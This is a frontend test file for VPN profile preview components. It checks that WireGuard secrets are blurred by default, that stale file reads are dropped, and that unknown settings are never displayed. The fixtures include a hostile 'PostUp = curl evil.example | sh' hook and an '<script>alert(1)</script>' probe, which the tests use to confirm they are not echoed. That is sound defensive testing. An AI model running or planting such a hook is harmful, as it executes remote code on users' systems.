import React from "react";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { act, cleanup, fireEvent, render, screen } from "@testing-library/react";
import { MantineProvider } from "@mantine/core";
import { previewWireguardProfile } from "@tantalar/contracts";

const apiMock = vi.hoisted(() => ({ vpnProfilePreview: vi.fn() }));
vi.mock("../src/api", () => ({ api: apiMock }));

import { VpnFilePreview, VpnSavedProfilePreview } from "../src/shell/VpnProfilePreview";

const PRIVATE = `${"P".repeat(42)}Q=`;
const PRESHARED = `${"S".repeat(42)}w=`;
const conf = (endpoint = "vpn.example.net:51820", extra = "") =>
  `[Interface]\nPrivateKey = ${PRIVATE}\nAddress = 10.72.0.2/32\nDNS = 10.72.0.1\n# account 4242 secret note\n[Peer]\nPublicKey = ${"B".repeat(42)}A=\nPresharedKey = ${PRESHARED}\nEndpoint = ${endpoint}\nAllowedIPs = 0.0.0.0/0\n${extra}`;
const file = (text: string, name = "provider.conf") => new File([text], name, { type: "text/plain" });
const ui = (node: React.ReactNode) => render(<MantineProvider env="test">{node}</MantineProvider>);
const valueOf = (text: string) => screen.getByText(text).closest(".tantalar-vpn-preview__value");
const DANGEROUS = [PRIVATE, PRESHARED, "secret note", "4242", "PostUp", "evil", "<img"];

beforeAll(() => {
  Object.defineProperty(window, "matchMedia", {
    writable: true,
    value: () => ({ matches: false, media: "", onchange: null, addListener() {}, removeListener() {}, addEventListener() {}, removeEventListener() {}, dispatchEvent: () => false }),
  });
});
beforeEach(() => { apiMock.vpnProfilePreview.mockReset(); });
afterEach(cleanup);

describe("VpnFilePreview", () => {
  it("shows allowlisted values blurred by default, with an accessible switch to show them", async () => {
    ui(<VpnFilePreview file={file(conf("vpn.example.net:51820", "PostUp = curl evil.example | sh\n"))} />);
    expect(await screen.findByText("File preview")).toBeTruthy();
    const endpoint = valueOf("vpn.example.net:51820");
    expect(endpoint?.getAttribute("data-concealed")).toBe("true");
    expect(endpoint?.querySelector("[aria-hidden='true']")).toBeTruthy();
    expect(screen.getAllByText("Hidden")).toHaveLength(4);
    const toggle = screen.getByRole("switch", { name: "Show values" });
    expect((toggle as HTMLInputElement).checked).toBe(false);
    fireEvent.click(toggle);
    expect(valueOf("vpn.example.net:51820")?.hasAttribute("data-concealed")).toBe(false);
    expect(screen.queryByText("Hidden")).toBeNull();
    expect(screen.getByText("Private key present, preshared key present")).toBeTruthy();
    // Unknown settings are reported with fixed text and never named.
    expect(screen.getByText(/settings that Tantalar does not accept/)).toBeTruthy();
    for (const value of DANGEROUS) expect(document.body.innerHTML).not.toContain(value);
  });

  it("blurs again when a different file is chosen", async () => {
    const view = ui(<VpnFilePreview file={file(conf())} />);
    fireEvent.click(await screen.findByRole("switch", { name: "Show values" }));
    expect(valueOf("vpn.example.net:51820")?.hasAttribute("data-concealed")).toBe(false);
    view.rerender(<MantineProvider env="test"><VpnFilePreview file={file(conf("198.51.100.7:51820"))} /></MantineProvider>);
    expect(await screen.findByText("198.51.100.7:51820")).toBeTruthy();
    expect(valueOf("198.51.100.7:51820")?.getAttribute("data-concealed")).toBe("true");
    expect((screen.getByRole("switch", { name: "Show values" }) as HTMLInputElement).checked).toBe(false);
  });

  it("ignores a slow read of an older file", async () => {
    let finishOld!: (text: string) => void;
    const old = file(conf("old.example.net:51820"));
    old.text = () => new Promise(resolve => { finishOld = resolve; });
    const view = ui(<VpnFilePreview file={old} />);
    view.rerender(<MantineProvider env="test"><VpnFilePreview file={file(conf("new.example.net:51820"))} /></MantineProvider>);
    expect(await screen.findByText("new.example.net:51820")).toBeTruthy();
    await act(async () => finishOld(conf("old.example.net:51820")));
    expect(screen.queryByText("old.example.net:51820")).toBeNull();
    expect(screen.getByText("new.example.net:51820")).toBeTruthy();
  });

  it("reports malformed and oversized files without echoing their text", async () => {
    const view = ui(<VpnFilePreview file={file("not a profile <script>alert(1)</script>\nPrivateKey = leaked")} />);
    expect(await screen.findByText("The file needs one [Interface] section.")).toBeTruthy();
    expect(screen.getByText("Some lines are not in the form Name = value.")).toBeTruthy();
    expect(document.body.innerHTML).not.toMatch(/<script|alert\(1\)|leaked/);
    view.rerender(<MantineProvider env="test"><VpnFilePreview file={file("x".repeat(70_000))} /></MantineProvider>);
    expect(await screen.findByRole("alert")).toHaveProperty("textContent", "Choose a WireGuard file smaller than 64 KiB.");
  });
});

describe("VpnSavedProfilePreview", () => {
  const saved = { source: "active" as const, preview: previewWireguardProfile(conf()) };

  it("loads only on demand and shows the server summary blurred", async () => {
    apiMock.vpnProfilePreview.mockResolvedValue(saved);
    ui(<VpnSavedProfilePreview profileKey="wg-a" />);
    expect(apiMock.vpnProfilePreview).not.toHaveBeenCalled();
    const button = screen.getByRole("button", { name: "Saved profile" });
    expect(button.getAttribute("aria-expanded")).toBe("false");
    fireEvent.click(button);
    expect(await screen.findByText("Protected downloads use this profile.")).toBeTruthy();
    expect(apiMock.vpnProfilePreview).toHaveBeenCalledTimes(1);
    expect(valueOf("vpn.example.net:51820")?.getAttribute("data-concealed")).toBe("true");
    expect(screen.getByRole("button", { name: "Saved profile" }).getAttribute("aria-expanded")).toBe("true");
    for (const value of DANGEROUS) expect(document.body.innerHTML).not.toContain(value);
  });

  it("closes, blurs and drops a pending reply when the saved profile changes", async () => {
    let reply!: (value: typeof saved) => void;
    apiMock.vpnProfilePreview.mockImplementationOnce(() => new Promise(resolve => { reply = resolve; }));
    const view = ui(<VpnSavedProfilePreview profileKey="wg-a" />);
    fireEvent.click(screen.getByRole("button", { name: "Saved profile" }));
    expect(screen.getByText("Loading saved profile…")).toBeTruthy();
    view.rerender(<MantineProvider env="test"><VpnSavedProfilePreview profileKey="wg-b" /></MantineProvider>);
    await act(async () => reply(saved));
    expect(screen.queryByText("Loading saved profile…")).toBeNull();
    expect(screen.queryByText("Protected downloads use this profile.")).toBeNull();
    expect(screen.getByRole("button", { name: "Saved profile" }).getAttribute("aria-expanded")).toBe("false");

    apiMock.vpnProfilePreview.mockResolvedValue(saved);
    fireEvent.click(screen.getByRole("button", { name: "Saved profile" }));
    fireEvent.click(await screen.findByRole("switch", { name: "Show values" }));
    expect(valueOf("vpn.example.net:51820")?.hasAttribute("data-concealed")).toBe(false);
    view.rerender(<MantineProvider env="test"><VpnSavedProfilePreview profileKey="wg-c" /></MantineProvider>);
    expect(screen.queryByText("vpn.example.net:51820")).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Saved profile" }));
    expect(valueOf(await screen.findByText("vpn.example.net:51820").then(node => node.textContent!))?.getAttribute("data-concealed")).toBe("true");
  });

  it("shows the server's fixed error message", async () => {
    apiMock.vpnProfilePreview.mockRejectedValue(new Error("No WireGuard profile is saved."));
    ui(<VpnSavedProfilePreview profileKey="wg-a" />);
    fireEvent.click(screen.getByRole("button", { name: "Saved profile" }));
    expect((await screen.findByRole("alert")).textContent).toBe("No WireGuard profile is saved.");
  });
});
